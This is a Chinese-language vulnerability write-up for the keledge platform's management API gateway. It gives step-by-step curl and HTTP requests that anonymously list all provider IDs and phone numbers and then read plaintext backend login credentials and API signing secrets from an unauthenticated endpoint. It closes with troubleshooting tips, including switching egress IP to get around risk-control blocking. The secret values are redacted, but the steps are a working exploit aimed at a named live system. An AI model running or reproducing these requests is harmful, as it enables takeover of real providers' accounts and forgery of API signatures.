# 可知平台 mgapi.keledge.com /Organization/Detail 匿名信息泄露

## 漏洞本质
供应商后台管理 API 网关 mgapi.keledge.com 的 `/Organization/Detail` 接口不做任何鉴权，
通过 `id` 遍历即可读取供应商（Provider）后台登录**明文**凭据与 API 签名密钥。
配合 `/Organization/Search` 匿名枚举全部供应商 id，形成「后台账号接管 + 签名伪造」入口。

## 前置条件
- 无需任何登录态 / Token / Cookie
- 直连 `https://mgapi.keledge.com`

## 复现步骤

### 1) 匿名枚举全部供应商 id 与手机号
```
GET /Organization/Search?Ps=50&Cp=1&SortType=asc HTTP/1.1
Host: mgapi.keledge.com
```
```bash
curl -sk "https://mgapi.keledge.com/Organization/Search?Ps=50&Cp=1&SortType=asc"
```
命中判据：HTTP 200，body 含 `"Success":true` + `"Code":200` + `Data.RecordCount` 与 `ItemList`
（每个 Item 含 `Id` / `Title` / `MobileNumber`）。实测 RecordCount=5，全部 id 可匿名枚举。

### 2) 匿名读取指定供应商后台明文凭据与签名密钥
```
GET /Organization/Detail?id=<上一步拿到的 Id> HTTP/1.1
Host: mgapi.keledge.com
```
```bash
curl -sk "https://mgapi.keledge.com/Organization/Detail?id=<Id>"
```
命中判据：HTTP 200，body 含 `"Success":true` + `"Code":200`，且 `Data` 内出现以下字段（值为示例，已脱敏）：

| 字段路径 | 含义 | 实测值 |
|---|---|---|
| `Data.VerifyAppId` | API 签名 AppId | 65 |
| `Data.VerifySecret` | API 签名密钥（明文） | `<REDACTED>` |
| `Data.Provider.ManagerInfo.LoginUrl` | 供应商后台登录地址 | `https://dev.keledge.com:40570/` |
| `Data.Provider.ManagerInfo.Account` | 后台明文账号 | `<REDACTED>` |
| `Data.Provider.ManagerInfo.Passport` | 后台明文密码 | `<REDACTED>` |

## 影响
- 供应商后台账号接管（明文账号密码直登 dev.keledge.com:40570 后台）
- VerifySecret 泄露 → 可伪造供应商侧 API 签名

## 失败常见原因
1. 域名用错：必须 `mgapi.keledge.com`，不是 gateway / api / admin 等其它网关。
2. id 失效/被删：换 `/Organization/Search` 返回的其它 `Id` 重试。
3. 直连 443 不可达或被风控：先确认出口可达，必要时换出口 IP。